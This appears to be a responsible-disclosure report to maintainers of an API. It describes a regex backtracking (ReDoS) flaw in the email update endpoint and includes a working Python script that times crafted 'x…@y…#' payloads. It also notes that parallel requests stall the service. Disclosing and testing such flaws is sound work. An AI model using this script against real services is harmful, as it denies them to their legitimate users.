# Email update endpoint hangs on long crafted addresses

Hi all,

While fuzzing the profile endpoints I noticed that changing a user's email can
tie up a server worker for a very long time. The time grows sharply with the
length of the input, which points to catastrophic backtracking in the email
validation pattern.

Setup: log in as my own test user `thistle_qa` and take the token.

```python
import time, requests

base = "http://vampi.example.test"
token = "<token for thistle_qa>"
for n in (16, 20, 24, 28):
    payload = {"email": "x" * n + "@" + "y" * n + "#"}
    t0 = time.time()
    requests.put(
        f"{base}/users/v1/thistle_qa/email",
        json=payload,
        headers={"Authorization": f"Bearer {token}"},
    )
    print(n, round(time.time() - t0, 2))
```

On my machine the times roughly double with every few extra characters. A
handful of parallel requests keeps the API busy for minutes.

I understand this is an availability issue rather than a data leak, but I
wanted you to know.

Regards,
thistle (thistle_qa@example.com)
